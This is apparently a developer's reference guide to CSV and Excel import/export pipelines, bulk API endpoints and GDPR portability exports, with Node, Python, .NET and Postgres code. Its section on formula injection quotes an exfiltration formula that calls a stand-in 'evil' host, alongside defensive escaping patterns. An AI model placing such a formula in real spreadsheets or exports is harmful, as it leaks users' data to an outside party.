---
created: 2026-12-01
updated: 2026-12-01
tags: [software, backend, csv, import, export, bulk, data-portability, postgres, jobs]
source: claude-chat
cssclasses: [sec-backend]
type: guide
summary: "Build safe, user-friendly data import and export: upload → detect encoding/delimiter → column mapping → row validation with an error report → dry run → batched commit through a staging table with COPY → undo; streaming exports with formula-injection protection, Excel quirks, NDJSON/Parquet options, async export jobs with expiring links, bulk API endpoints with per-item results, and GDPR/CCPA data-portability exports — with code in Node, Python and .NET."
use-when: ["letting users import contacts, products, licences or records from a CSV or Excel file", "adding Export to CSV/Excel to a dashboard", "exporting a user's data for a GDPR access/portability request", "designing a bulk create/update API endpoint", "moving customers from a competitor's export into your app", "processing a large file without timeouts or memory blow-ups"]
stack: [postgres, typescript, node, python, csharp, csv, excel, ndjson, parquet]
level: intermediate
verified: 2026-12-01
---

# CSV Import, Export and Bulk Data Operations

> [!summary] TL;DR
> - **Import is a job, not a request.** Upload the file to object storage, parse it **streaming** in a background job, validate every row, show a **preview with per-row errors**, let the user **map columns**, then commit in batches via a **staging table + `COPY`** and an upsert. Keep an import id on every created row so the whole import can be **undone**.
> - Expect real-world files: UTF-8 with or without **BOM**, Windows-1252 from old Excel, **semicolon** delimiters in decimal-comma locales, quoted newlines, leading zeros (`00123`), dates in three formats, and `1.23E+11` where a phone number used to be.
> - **Exports stream** (never load all rows into memory). Small → direct download; large → async job, file in storage, **signed link that expires**, notification when ready.
> - **Escape formula injection** in CSV/Excel exports: prefix cells starting with `=`, `+`, `-`, `@`, tab or carriage return with a single quote.
> - Bulk APIs take ≤ N items, are **idempotent**, and return **per-item results**; anything bigger becomes a job resource (`202 Accepted` + status URL).
> - Data-portability exports (UK/EU GDPR Art. 15/20, US state laws like CCPA) are **structured, machine-readable** (JSON/CSV in a zip), cover all the user's data, and are delivered securely within the legal deadline.

## Use this note when
- A product needs "Import from CSV/Excel" or "Export".
- Handling a data subject access or portability request.
- Designing bulk endpoints or admin bulk edits.
- Migrating customers from another tool.
- Wrong note? Table UI and filtered exports on the web: [[Data Tables, Filters and Dashboards in React]]. File uploads and storage: [[File Storage and CDNs]]. Job queues: [[Background Jobs and Queues]]. Legal deadlines for access/erasure requests: [[GDPR and Data Protection for Small Apps]]. Data formats in general: [[Data Formats and Serialisation Cheat Sheet]]. Encryption-preserving vault import/export for security apps: [[Vault Formats and Import-Export]].

## Import: the pipeline

```text
1. Upload            browser → presigned PUT → object storage (imports/{org}/{importId}/source.csv)
2. Sniff             job: detect encoding, BOM, delimiter, header row, row count estimate (first 64 KB)
3. Map               UI: user maps file columns → fields; auto-suggest by header name; save mapping as template
4. Validate          job: stream rows → normalise → validate → write results to import_rows (status, errors)
5. Preview           UI: counts (new / update / skip / error), first errors, download error CSV
6. Confirm           user chooses: skip invalid rows, or fix and re-upload
7. Commit            job: batch 1–5k rows → staging (COPY) → upsert into target in a transaction per batch
8. Report            notification: "1,204 created, 87 updated, 12 skipped" + link to error file
9. Undo (optional)   delete/restore rows tagged with import_id within N days
```

### Schema

Not run — check before use. Postgres 16–18.

```sql
create table imports (
  id            uuid primary key default gen_random_uuid(),
  org_id        uuid not null,
  created_by    uuid not null,
  kind          text not null,                    -- 'contacts', 'products', 'licence_keys'
  status        text not null default 'uploaded'
                check (status in ('uploaded','sniffed','mapped','validating','validated','committing','done','failed','undone','canceled')),
  source_key    text not null,                    -- object storage key
  file_name     text not null,
  file_size     bigint not null,
  encoding      text,
  delimiter     text,
  has_header    boolean,
  mapping       jsonb,                            -- {"Email Address":"email","Company":"company", ...}
  options       jsonb not null default '{}',      -- {"onDuplicate":"update"|"skip", "dateFormat":"DMY"}
  total_rows    int,
  valid_rows    int,
  error_rows    int,
  created_rows  int not null default 0,
  updated_rows  int not null default 0,
  skipped_rows  int not null default 0,
  error_report_key text,
  started_at    timestamptz,
  finished_at   timestamptz,
  created_at    timestamptz not null default now()
);

create table import_rows (
  import_id   uuid not null references imports(id) on delete cascade,
  row_number  int not null,                       -- 1-based, as the user sees it in Excel (header = 1)
  data        jsonb not null,                     -- normalised values after mapping
  errors      jsonb,                              -- [{"field":"email","message":"Invalid email"}]
  action      text,                               -- 'create' | 'update' | 'skip'
  target_id   uuid,
  primary key (import_id, row_number)
);

-- Every importable table carries the import that created/last changed it
alter table contacts add column import_id uuid references imports(id);
create index contacts_import_idx on contacts (import_id) where import_id is not null;
```

For very large files (millions of rows) skip `import_rows` for valid rows and keep only errors plus counters; validate and commit in one streaming pass after the user confirms the mapping on a sample.

### Limits to set (and show in the UI)

| Limit | Typical value | Why |
|---|---|---|
| File size | 10–50 MB for self-serve; larger via support | Parsing time, abuse |
| Rows | 10k–100k self-serve | Job duration, undo size |
| Columns | ≤ 200 | Mapping UI sanity |
| Cell length | ≤ 10k characters | Memory, DB limits |
| Concurrent imports per org | 1–2 | Lock contention, fairness |
| Accepted types | `.csv`, `.tsv`, `.txt`, `.xlsx` | Don't accept `.xls`/`.xlsm` unless needed (macros, old format parsers) |

Check the **declared** content type and size at presign time, then the **actual** size and magic bytes in the job. See [[File Storage and CDNs]].

## Real-world CSV problems and fixes

| Problem | Symptom | Fix |
|---|---|---|
| UTF-8 BOM (`EF BB BF`) | First header is `﻿Email`, mapping fails | Strip BOM (`bom: true` in csv-parse; `utf-8-sig` in Python) |
| Windows-1252 / Latin-1 file from old Excel | `Ã©` instead of `é`, or decode errors | Detect (try UTF-8 strict, fall back to cp1252; or `chardet`/`jschardet`), let the user override |
| Semicolon delimiter (German, French, many EU Excel locales) | One giant column | Sniff delimiter from first lines (`,` `;` `\t` `|`) by consistent field counts |
| Quoted fields with commas/newlines | Rows split wrongly | Use a real CSV parser, never `split(",")` |
| Leading zeros stripped (`00123` → `123`) by Excel | Wrong IDs, postcodes | Treat as text; warn that Excel strips zeros; accept both |
| Scientific notation (`1.23457E+11`) | Phone numbers/IDs destroyed by Excel | Detect pattern and error with a hint ("format the column as Text in Excel") |
| Dates `01/02/2026` | Jan 2 or Feb 1? | Ask for format in options; detect unambiguous ones (`2026-02-01`, `13/02/2026`); never guess silently on ambiguous |
| Decimal comma (`1.234,56`) | Wrong numbers | Locale option; parse with explicit separators |
| Trailing empty rows/columns | Phantom errors | Skip fully empty rows; ignore empty trailing headers |
| Duplicate headers | Mapping ambiguity | Suffix (`Email`, `Email (2)`) and make the user choose |
| Mixed line endings, `\r` only | One row | Parser handles `\r\n`, `\n`, `\r` |
| Excel's "CSV UTF-8" vs "CSV" export | Encoding differs | Tell users to pick "CSV UTF-8" in help text |
| Formulas in input (`=HYPERLINK(...)`) | Stored, then exported dangerously | Store as text; escape on export |
| Booleans as `Yes/No`, `TRUE/FALSE`, `1/0`, `x` | Inconsistent | Normalise a documented set; error on others |

## Node: streaming validation with csv-parse and Zod

Not run — check before use. Node 24/26, `csv-parse` 5/6, `iconv-lite`, Zod 4, AWS SDK v3 against S3/R2.

```ts
// jobs/import-validate.ts
import { parse } from "csv-parse";
import iconv from "iconv-lite";
import { z } from "zod";
import { GetObjectCommand } from "@aws-sdk/client-s3";
import { s3, BUCKET } from "../storage";
import { sql } from "../db";
import type { Readable } from "node:stream";

const Contact = z.object({
  email: z.string().trim().toLowerCase().pipe(z.email({ message: "Invalid email" })),
  name: z.string().trim().max(200).optional().default(""),
  company: z.string().trim().max(200).optional().default(""),
  phone: z
    .string()
    .trim()
    .optional()
    .refine((v) => !v || !/^\d(\.\d+)?E\+\d+$/i.test(v), "Phone looks like scientific notation — format the column as Text in Excel")
    .transform((v) => v?.replace(/[^\d+]/g, "") || undefined),
  tags: z.string().optional().transform((v) => (v ? v.split(/[;,|]/).map((t) => t.trim()).filter(Boolean).slice(0, 20) : [])),
  subscribed: z
    .string()
    .optional()
    .transform((v, ctx) => {
      if (v === undefined || v === "") return false;
      const s = v.trim().toLowerCase();
      if (["yes", "y", "true", "1", "x"].includes(s)) return true;
      if (["no", "n", "false", "0"].includes(s)) return false;
      ctx.addIssue({ code: "custom", message: `Unrecognised value "${v}" (use yes/no)` });
      return z.NEVER;
    }),
});
type ContactRow = z.infer<typeof Contact>;

export async function validateImport(importId: string) {
  const [imp] = await sql`update imports set status = 'validating', started_at = now() where id = ${importId} and status = 'mapped' returning *`;
  if (!imp) return; // already processed (idempotent)

  const obj = await s3.send(new GetObjectCommand({ Bucket: BUCKET, Key: imp.source_key }));
  const raw = obj.Body as Readable;
  const decoded = imp.encoding && imp.encoding !== "utf-8" ? raw.pipe(iconv.decodeStream(imp.encoding)) : raw;

  const parser = decoded.pipe(
    parse({
      bom: true,
      delimiter: imp.delimiter ?? ",",
      columns: imp.has_header ? (h: string[]) => h.map((x) => x.trim()) : false,
      relax_column_count: true,
      skip_empty_lines: true,
      trim: false,
      max_record_size: 100_000,
    }),
  );

  const mapping: Record<string, keyof ContactRow> = imp.mapping;
  const seenEmails = new Set<string>();
  let rowNumber = imp.has_header ? 1 : 0;
  let total = 0, valid = 0, errors = 0;
  let batch: { row_number: number; data: unknown; errors: unknown; action: string | null }[] = [];

  const flush = async () => {
    if (!batch.length) return;
    await sql`
      insert into import_rows ${sql(batch.map((b) => ({ import_id: importId, ...b })), "import_id", "row_number", "data", "errors", "action")}
      on conflict (import_id, row_number) do update set data = excluded.data, errors = excluded.errors, action = excluded.action`;
    batch = [];
  };

  for await (const record of parser) {
    rowNumber++;
    total++;
    if (total > 100_000) throw new Error("Row limit exceeded (100,000)");

    // Apply mapping: file column → field
    const mapped: Record<string, string> = {};
    for (const [col, field] of Object.entries(mapping)) mapped[field] = record[col] ?? "";

    const result = Contact.safeParse(mapped);
    if (!result.success) {
      errors++;
      batch.push({
        row_number: rowNumber,
        data: mapped,
        errors: result.error.issues.map((i) => ({ field: String(i.path[0] ?? ""), message: i.message })),
        action: "skip",
      });
    } else if (seenEmails.has(result.data.email)) {
      errors++;
      batch.push({ row_number: rowNumber, data: result.data, errors: [{ field: "email", message: "Duplicate email in this file" }], action: "skip" });
    } else {
      seenEmails.add(result.data.email);
      valid++;
      batch.push({ row_number: rowNumber, data: result.data, errors: null, action: null }); // create/update decided below
    }
    if (batch.length >= 1000) await flush();
  }
  await flush();

  // Decide create vs update in one set-based query
  await sql`
    update import_rows r
    set target_id = m.contact_id,
        action = case when m.contact_id is null then 'create'
                      when ${imp.options?.onDuplicate ?? "update"} = 'skip' then 'skip'
                      else 'update' end
    from (
      select r0.row_number, c.id as contact_id
      from import_rows r0
      left join contacts c on c.org_id = ${imp.org_id} and c.email = r0.data->>'email'
      where r0.import_id = ${importId} and r0.errors is null
    ) m
    where r.import_id = ${importId} and r.row_number = m.row_number`;

  await sql`update imports set status = 'validated', total_rows = ${total}, valid_rows = ${valid}, error_rows = ${errors}
            where id = ${importId}`;
}
```

Notes:
- Row numbers match what the user sees in Excel (header is row 1), so error reports are actionable.
- `for await` over the parser applies backpressure: memory stays flat regardless of file size.
- Zod 4's `z.email()` is the top-level email validator; check Zod docs if on v3 (`z.string().email()`).
- Sniffing (step 2) reads the first 64 KB: try UTF-8 decoding with `new TextDecoder("utf-8", { fatal: true })`; on failure suggest `windows-1252`; count delimiters per line and pick the one with consistent non-zero counts.

## Commit with a staging table and COPY

`COPY` is the fastest way into Postgres (tens to hundreds of thousands of rows per second). Stage, then upsert set-based.

```ts
// jobs/import-commit.ts — Not run — check before use. postgres.js supports COPY via writable streams.
import { sql } from "../db";
import { pipeline } from "node:stream/promises";
import { Readable } from "node:stream";

export async function commitImport(importId: string) {
  const [imp] = await sql`update imports set status = 'committing' where id = ${importId} and status = 'validated' returning *`;
  if (!imp) return;

  let lastRow = 0;
  for (;;) {
    const rows = await sql<{ row_number: number; data: any; action: string }[]>`
      select row_number, data, action from import_rows
      where import_id = ${importId} and errors is null and action in ('create','update') and row_number > ${lastRow}
      order by row_number limit 5000`;
    if (!rows.length) break;
    lastRow = rows.at(-1)!.row_number;

    await sql.begin(async (tx) => {
      await tx`create temp table stage_contacts (
                 email text, name text, company text, phone text, tags text[], subscribed boolean, row_number int
               ) on commit drop`;
      const lines = rows.map((r) =>
        [r.data.email, r.data.name, r.data.company, r.data.phone ?? "", pgArray(r.data.tags), r.data.subscribed, r.row_number]
          .map(copyEscape).join("\t") + "\n");
      const writable = await tx`copy stage_contacts (email, name, company, phone, tags, subscribed, row_number) from stdin`.writable();
      await pipeline(Readable.from(lines), writable);

      const res = await tx`
        insert into contacts (org_id, email, name, company, phone, tags, subscribed, import_id)
        select ${imp.org_id}, s.email, s.name, s.company, nullif(s.phone, ''), s.tags, s.subscribed, ${importId}
        from stage_contacts s
        on conflict (org_id, email) do update set
          name = coalesce(nullif(excluded.name, ''), contacts.name),     -- don't wipe existing values with blanks
          company = coalesce(nullif(excluded.company, ''), contacts.company),
          phone = coalesce(excluded.phone, contacts.phone),
          tags = (select array(select distinct unnest(contacts.tags || excluded.tags))),
          subscribed = contacts.subscribed or excluded.subscribed,        -- never silently unsubscribe? decide per field
          import_id = excluded.import_id,
          updated_at = now()
        where ${imp.options?.onDuplicate ?? "update"} = 'update'
        returning (xmax = 0) as inserted`;
      const created = res.filter((r) => r.inserted).length;
      await tx`update imports set created_rows = created_rows + ${created}, updated_rows = updated_rows + ${res.length - created}
               where id = ${importId}`;
    });
  }
  await sql`update imports set status = 'done', finished_at = now() where id = ${importId}`;
}

function copyEscape(v: unknown): string {
  if (v === null || v === undefined) return "\\N";
  return String(v).replace(/\\/g, "\\\\").replace(/\t/g, "\\t").replace(/\n/g, "\\n").replace(/\r/g, "\\r");
}
function pgArray(a: string[]): string {
  return "{" + a.map((x) => '"' + x.replace(/\\/g, "\\\\").replace(/"/g, '\\"') + '"').join(",") + "}";
}
```

Design decisions to make explicit in the UI:
- **Blank cells**: "leave existing value" (default) or "clear value".
- **Duplicates**: update or skip; match key (email, external id, SKU).
- **Consent fields**: importing `subscribed = yes` for marketing requires that you actually hold consent for those people; ask the importer to confirm and record the source. See [[GDPR and Data Protection for Small Apps]].
- **Side effects**: imported contacts should not trigger welcome emails or webhooks per row unless the user asks; send one summary event.

### Undo

For creates: `delete from contacts where import_id = $1 and created_at >= $import_started` (only rows still carrying that import id). For updates: store the **previous values** in an `import_changes(import_id, target_id, before jsonb)` table during commit, and restore them. Offer undo for 7–30 days, then purge `import_rows`/`import_changes`.

## Python: same idea with the standard library

```python
# Not run — check before use. Python 3.13+, psycopg 3.
import csv, io, codecs
import psycopg

def sniff(sample: bytes) -> tuple[str, str]:
    try:
        text = sample.decode("utf-8-sig")
        encoding = "utf-8-sig"
    except UnicodeDecodeError:
        text = sample.decode("cp1252", errors="replace")
        encoding = "cp1252"
    dialect = csv.Sniffer().sniff(text[:20000], delimiters=",;\t|")
    return encoding, dialect.delimiter

def stream_rows(fileobj, encoding: str, delimiter: str):
    reader = csv.DictReader(io.TextIOWrapper(fileobj, encoding=encoding, newline=""), delimiter=delimiter)
    for i, row in enumerate(reader, start=2):              # header is row 1
        yield i, {k.strip(): (v or "").strip() for k, v in row.items() if k}

def copy_to_stage(conn: psycopg.Connection, rows: list[tuple]):
    with conn.cursor() as cur:
        cur.execute("create temp table stage_contacts (email text, name text, company text) on commit drop")
        with cur.copy("copy stage_contacts (email, name, company) from stdin") as copy:
            for r in rows:
                copy.write_row(r)                            # psycopg handles escaping
        cur.execute("""
            insert into contacts (org_id, email, name, company)
            select %s, email, name, company from stage_contacts
            on conflict (org_id, email) do update set name = excluded.name, company = excluded.company
        """, (ORG_ID,))
```

`csv.Sniffer` is a heuristic; always let the user override the delimiter. For heavy data work, **Polars** (`pl.scan_csv` lazy, streaming) or **DuckDB** (`read_csv_auto`) parse and validate millions of rows quickly.

## .NET: CsvHelper or Sep

```csharp
// Not run — check before use. .NET 10, CsvHelper 33+, Npgsql binary COPY.
using CsvHelper;
using CsvHelper.Configuration;
using System.Globalization;
using Npgsql;

var config = new CsvConfiguration(CultureInfo.InvariantCulture)
{
    DetectDelimiter = true,
    DetectDelimiterValues = [",", ";", "\t", "|"],
    TrimOptions = TrimOptions.Trim,
    MissingFieldFound = null,
    BadDataFound = ctx => errors.Add((ctx.Context.Parser!.RawRow, "Malformed row")),
    PrepareHeaderForMatch = a => a.Header.Trim().ToLowerInvariant(),
};

using var reader = new StreamReader(stream, detectEncodingFromByteOrderMarks: true);
using var csv = new CsvReader(reader, config);

await using var conn = await dataSource.OpenConnectionAsync(ct);
await using var importer = await conn.BeginBinaryImportAsync(
    "COPY stage_contacts (email, name, company, row_number) FROM STDIN (FORMAT BINARY)", ct);

await foreach (var row in csv.GetRecordsAsync<ContactCsv>(ct))
{
    var rowNumber = csv.Context.Parser!.RawRow;
    if (!MailAddressValid(row.Email)) { errors.Add((rowNumber, "Invalid email")); continue; }
    await importer.StartRowAsync(ct);
    await importer.WriteAsync(row.Email.Trim().ToLowerInvariant(), NpgsqlTypes.NpgsqlDbType.Text, ct);
    await importer.WriteAsync(row.Name ?? "", NpgsqlTypes.NpgsqlDbType.Text, ct);
    await importer.WriteAsync(row.Company ?? "", NpgsqlTypes.NpgsqlDbType.Text, ct);
    await importer.WriteAsync((int)rowNumber, NpgsqlTypes.NpgsqlDbType.Integer, ct);
}
await importer.CompleteAsync(ct);

public sealed record ContactCsv(string Email, string? Name, string? Company);
```

`Sep` (nietras/Sep) is a much faster .NET CSV parser for very large files; CsvHelper is the most feature-complete.

## Excel (.xlsx) input and output

| Need | Node | Python | .NET |
|---|---|---|---|
| Read xlsx | ExcelJS (streaming reader), SheetJS | openpyxl (`read_only=True`), Polars/pandas via calamine | ClosedXML, ExcelDataReader, Sylvan.Data.Excel |
| Write xlsx | ExcelJS (streaming writer) | openpyxl (`write_only=True`), XlsxWriter | ClosedXML, MiniExcel |

- Read only the **first sheet** by default; let the user pick if several.
- Cells come typed (dates as numbers with formats); convert using the cell's format, not by guessing.
- `.xlsx` is a zip: guard against **zip bombs** (cap uncompressed size and entry count) and huge shared-string tables.
- SheetJS's current releases are distributed from its own CDN (the npm registry copy is old); check licensing and install instructions before adding it.
- Excel caps a sheet at 1,048,576 rows and 16,384 columns; CSV exports bigger than that won't open fully in Excel — offer filtering or splitting.

## Export

### Formula injection (CSV injection)

A cell beginning with `=`, `+`, `-`, `@` (and tab `\t`, carriage return `\r`) can be interpreted as a formula by Excel/LibreOffice/Sheets, enabling data exfiltration (`=HYPERLINK("https://evil/?"&A1, "click")`) or worse with DDE in old setups. OWASP's recommendation: prefix with a single quote and escape properly.

```ts
// lib/csv-safe.ts — Not run — check before use.
const DANGEROUS = /^[=+\-@\t\r]/;

export function csvCell(value: unknown): string {
  if (value === null || value === undefined) return "";
  let s = value instanceof Date ? value.toISOString() : String(value);
  if (DANGEROUS.test(s)) s = "'" + s;                    // neutralise formulas
  if (/[",\n\r]/.test(s) || s !== s.trim()) s = '"' + s.replace(/"/g, '""') + '"';
  return s;
}

export function csvLine(values: unknown[]): string {
  return values.map(csvCell).join(",") + "\r\n";          // RFC 4180 uses CRLF
}
```

```python
# Not run — check before use.
DANGEROUS = ("=", "+", "-", "@", "\t", "\r")

def csv_cell(v) -> str:
    if v is None:
        return ""
    s = v.isoformat() if hasattr(v, "isoformat") else str(v)
    return "'" + s if s.startswith(DANGEROUS) else s     # then let csv.writer do quoting
```

Trade-off: legitimate negative numbers (`-12.50`) also get a quote prefix. Export numbers as numbers (not strings) and only prefix **string** fields, or accept the quote in numeric-looking user text.

### Streaming CSV export (Node, Hono)

```ts
// Not run — check before use. Streams rows with a server-side cursor; memory stays flat.
import { Hono } from "hono";
import { stream } from "hono/streaming";
import { sql } from "../db";
import { csvLine } from "../lib/csv-safe";

export const exportsRoute = new Hono<{ Variables: { orgId: string } }>();

exportsRoute.get("/v1/contacts/export.csv", async (c) => {
  const orgId = c.get("orgId");
  const q = c.req.query("q") ?? "";
  c.header("Content-Type", "text/csv; charset=utf-8");
  c.header("Content-Disposition", `attachment; filename="contacts-${new Date().toISOString().slice(0, 10)}.csv"`);
  c.header("Cache-Control", "no-store");
  return stream(c, async (s) => {
    await s.write("﻿");                                // BOM so Excel opens UTF-8 correctly
    await s.write(csvLine(["Email", "Name", "Company", "Phone", "Tags", "Subscribed", "Created (UTC)"]));
    const cursor = sql`
      select email, name, company, phone, array_to_string(tags, ';') as tags, subscribed, created_at
      from contacts where org_id = ${orgId} and (${q} = '' or email ilike '%' || ${q} || '%')
      order by created_at, id`.cursor(1000);
    for await (const rows of cursor) {
      for (const r of rows) {
        await s.write(csvLine([r.email, r.name, r.company, r.phone, r.tags, r.subscribed ? "yes" : "no", r.created_at]));
      }
    }
  });
});
```

- Add the **UTF-8 BOM** for Excel users; omit it for API/machine consumers (or offer both).
- Use ISO 8601 UTC timestamps and say "(UTC)" in the header; money as decimal + currency column.
- Audit-log exports of personal data (who exported what, when). See [[Admin Back-Office]].
- Rate-limit export endpoints; they are expensive and a data-exfiltration path.

Postgres can also stream CSV directly: `COPY (select ...) TO STDOUT WITH (FORMAT csv, HEADER)` — fastest, but you lose per-cell formula escaping unless you escape in SQL (`case when col ~ '^[=+\-@\t\r]' then '''' || col else col end`).

### Async exports for big data

```text
POST /v1/exports {type:"contacts", filter:{...}, format:"csv"|"xlsx"|"ndjson"}  → 202 {id, status:"queued"}
job: stream query → gzip → multipart upload to storage (exports/{org}/{id}.csv.gz)
GET /v1/exports/{id} → {status:"ready", url:<signed, expires in 15 min>, rows: 412000, expiresAt}
notification: "Your export is ready" (in-app + email); file deleted after 7 days
```

| Format | Use for |
|---|---|
| CSV | Spreadsheets, most tools |
| XLSX | Non-technical users; multiple sheets; typed cells |
| NDJSON / JSON Lines | Developers, nested data, streaming ingest |
| JSON (single document) | Small portability exports, nested account data |
| Parquet | Analytics, data warehouses, very large exports (DuckDB/Polars can write it) |

Signed links: short expiry (minutes), regenerate on click from an authenticated page; never email a long-lived public link to personal data. See [[File Storage and CDNs]] and [[Notification System Backend - Inbox, Preferences and Fan-out]].

## Bulk API endpoints

For API clients (and your own admin UI) that create or update many items.

```http
POST /v1/contacts:batch
Idempotency-Key: 6f1c2d1e-...
Content-Type: application/json

{ "items": [ { "email": "a@example.com", "name": "A" }, { "email": "bad", "name": "B" } ],
  "options": { "onDuplicate": "update" } }
```

```http
HTTP/1.1 200 OK
{ "results": [
    { "index": 0, "status": "created", "id": "c_123" },
    { "index": 1, "status": "error", "error": { "type": "validation", "field": "email", "message": "Invalid email" } } ],
  "summary": { "created": 1, "updated": 0, "errors": 1 } }
```

Rules:
- Cap items per request (e.g. 100–1,000) and body size; larger → job resource.
- **Partial success** is normal: return 200 with per-item results (some APIs use 207 Multi-Status). Document whether the batch is atomic; offer `"atomic": true` (all-or-nothing in one transaction) as an option when it makes sense.
- **Idempotency-Key** on the whole batch; per-item `externalId` for natural dedupe.
- Authorise **per item** (org scope, permissions); never assume all ids belong to the caller. See [[API Security Hardening Checklist]] and [[API Styles and Realtime]].
- Rate limits count items, not just requests.

## Data portability and access exports (GDPR / CCPA)

| | UK GDPR | EU GDPR | US (state laws, e.g. CCPA/CPRA) |
|---|---|---|---|
| Right | Access (Art. 15) and portability (Art. 20) | Same | Right to know/access; portability "readily usable format" in several states |
| Deadline | 1 month, extendable by 2 months for complex requests (UK DUAA 2025 adds "stop the clock" for clarification — check ICO) | 1 month (+2) | Typically 45 days (+45) — varies by state |
| Format | Structured, commonly used, machine-readable for portability | Same | Portable, readily usable |
| Identity check | Proportionate verification | Same | Verifiable consumer request |

Implementation:
- One **export job** that walks every table holding the user's (or org's) personal data, using a registry so new tables can't be forgotten:

```ts
// Not run — check before use. A registry keeps exports and deletions complete.
export const personalDataRegistry = [
  { name: "profile",        query: (uid: string) => sql`select id, email, name, created_at from users where id = ${uid}` },
  { name: "contacts",       query: (uid: string) => sql`select * from contacts where owner_id = ${uid}` },
  { name: "notifications",  query: (uid: string) => sql`select id, category, data, created_at, read_at from notifications where recipient_id = ${uid}` },
  { name: "devices",        query: (uid: string) => sql`select kind, platform, app_version, last_seen_at from push_devices where user_id = ${uid}` },
  { name: "audit_events",   query: (uid: string) => sql`select action, at, ip_prefix from audit_events where actor_id = ${uid}` },
  // + files in object storage, third-party processors (payment provider data via their export, email provider logs)
] as const;
```

- Output a zip: `README.txt` (what each file contains), one JSON or CSV per dataset, attachments folder. Exclude other people's personal data and secrets (password hashes, API key hashes, internal fraud scores where legally exempt — check).
- Deliver via an authenticated download page with a short-lived link; log the request and completion for accountability.
- Same registry powers **erasure**. See [[GDPR and Data Protection for Small Apps]] and [[Admin Back-Office]].

## What great looks like
- [ ] Imports run as jobs from object storage, streaming, with row/size limits shown up front.
- [ ] Encoding, BOM and delimiter detected with user override; template CSV downloadable.
- [ ] Column mapping UI with auto-match and saved templates.
- [ ] Every row validated; error report shows Excel row numbers and is downloadable as CSV.
- [ ] Preview counts (create/update/skip/error) before committing; options for duplicates and blank cells.
- [ ] Commit in batches via staging + `COPY` + set-based upsert; progress visible; resumable.
- [ ] `import_id` on affected rows; undo available for a defined window.
- [ ] No per-row side effects (emails/webhooks) unless chosen; one summary notification.
- [ ] Exports stream; large exports async with expiring signed links and auto-deletion.
- [ ] Formula injection neutralised; UTF-8 BOM for Excel-bound CSV; ISO dates; money with currency.
- [ ] Exports audit-logged and rate-limited.
- [ ] Bulk API: capped, idempotent, per-item results, per-item authorisation.
- [ ] Data-portability export generated from a personal-data registry within legal deadlines.

## Worked example: moving customers from a competitor's CRM export into a SaaS

- Users download a CSV from their old tool (often ~40 columns, semicolon-delimited if their Excel is set to German/French, `Created Date` as `31.10.2025 14:03`).
- Upload → sniff detects `;` and UTF-8 BOM → mapping screen auto-matches `E-Mail` → email, `Firma` → company (synonym table per locale: `email`, `e-mail`, `correo`, `courriel`), unmapped columns can go to **custom fields** or be ignored.
- Date option: `DMY` chosen automatically because a value `31.10.2025` is unambiguous; stored as UTC using the org's time zone.
- Validation finds 37 rows with invalid emails and 12 duplicates inside the file; preview shows "4,203 new, 518 updates, 49 errors"; user downloads `errors.csv` (original columns + `Row`, `Errors`), fixes 30 and re-imports only those.
- Commit takes ~20 s for 4,700 rows via `COPY`; contacts get `import_id`; one in-app notification "Import finished". Marketing consent column mapped only after the user ticks "I have consent from these contacts to receive marketing email" (stored with the import).
- Undo used once by a user who mapped `Last name` into `Company` — restoring pre-import values from `import_changes`.

## Worked example 2: bulk licence-key import from a reseller for a desktop app

A Windows utility sells through its own store and a reseller bundle site; the reseller sends 10,000 pre-generated keys as CSV, and the publisher must load them so activation works.

- Format agreed up front: `key,sku,batch` UTF-8, no header ambiguity; a SHA-256 of the file is sent separately to detect tampering in transit.
- Import validates key format (checksum digit), SKU exists, no duplicates in file or database; keys are **hashed** on import (only hashes stored, as in [[Licence Server and Activation Backend]]), the source file deleted from storage after commit.
- Commit via staging + `insert ... on conflict (key_hash) do nothing returning`, counting conflicts as "already present".
- Export for the reseller's reconciliation each month: **redeemed key prefixes + redemption dates** only, as CSV with formula escaping (key prefixes can begin with `-`), via an expiring signed link in the reseller portal.
- Admin bulk action: "Revoke batch 2026-11-A" runs as a job with an audit entry and a webhook to the app's revocation list. See [[Admin Back-Office]].

## Common AI mistakes

| Mistake | Consequence | Fix |
|---|---|---|
| `text.split("\n").map(l => l.split(","))` | Breaks on quoted commas/newlines | Real CSV parser |
| Reading the whole file into memory | OOM on big files | Stream with backpressure |
| Parsing in the upload request | Timeouts, retries create duplicates | Job from object storage |
| Insert row-by-row with one query each | Minutes per thousand rows | `COPY` into staging + set-based upsert |
| One giant transaction for 1M rows | Long locks, WAL spikes, all-or-nothing failure | Batches of 1–5k with progress |
| Blank cells overwrite existing data | Data loss | "Leave existing" default |
| No row numbers in errors | Users can't fix anything | Excel-style row numbers + error CSV |
| Trusting `Content-Type` / extension | Disguised files | Magic bytes, size checks, parser limits |
| CSV export without formula escaping | CSV injection | Quote-prefix dangerous leading characters |
| No BOM for Excel users | Mojibake in Excel | Prefix `﻿` for spreadsheet downloads |
| Long-lived public export links | Personal data leak | Short-lived signed URLs, auto-delete |
| Import triggers per-row welcome emails | Mass spam, provider suspension | Suppress side effects during import |
| Bulk endpoint loops without per-item auth | BOLA across tenants | Authorise each item |

## FAQ

**CSV or XLSX for exports?** Offer CSV by default (universal) and XLSX for non-technical audiences who need types and multiple sheets.

**Should I validate in the browser too?** Yes for fast feedback on small files (Papa Parse in a Web Worker for preview), but the server job is authoritative.

**How do I handle custom fields?** Store mapped extra columns in a `custom jsonb` column validated against the org's custom-field definitions; index the ones used in filters.

**What if the import job dies halfway?** Batches commit independently and the job resumes from `last committed row_number` (store it on `imports`). Because upserts are idempotent and rows carry `import_id`, re-running is safe.

**How do I import into several related tables (orders + line items)?** Import parents first (with external ids), then children referencing external ids; resolve ids in the staging step with joins. Or accept a zip with one CSV per table and a documented order.

## Pitfalls
- **Time zones in dates without offsets**: decide the zone (org setting) and show it in the preview.
- **Collation/case for matching**: normalise emails to lowercase; use `citext` or lower() indexes.
- **Large error reports**: cap stored errors (e.g. first 10k) and summarise the rest.
- **Excel auto-formatting on re-open**: users export, edit, re-import, and Excel mangles IDs; recommend Google Sheets or "Import as Text", and validate defensively.
- **Concurrent edits during import**: an update import can overwrite changes made since the preview; compare `updated_at` and report conflicts, or lock the dataset briefly.
- **Background job timeouts on serverless**: long imports need a worker process, not a 30-second function. See [[Background Jobs and Queues]].

## Unverified / changes fast
- csv-parse major version (5 vs 6) and option names (`bom`, `relax_column_count`, `max_record_size`) — **check docs**.
- Zod 4 `z.email()` top-level API — believed current; **check** if pinned to Zod 3.
- SheetJS distribution and licence terms — **check sheetjs.com**.
- CsvHelper option names (`DetectDelimiter`, `DetectDelimiterValues`) and Npgsql `BeginBinaryImportAsync` signature — **check** against current versions.
- UK DUAA 2025 changes to subject access request timing ("stop the clock") — **check ICO guidance**.
- US state access-request deadlines — vary by state; **check** the specific law.

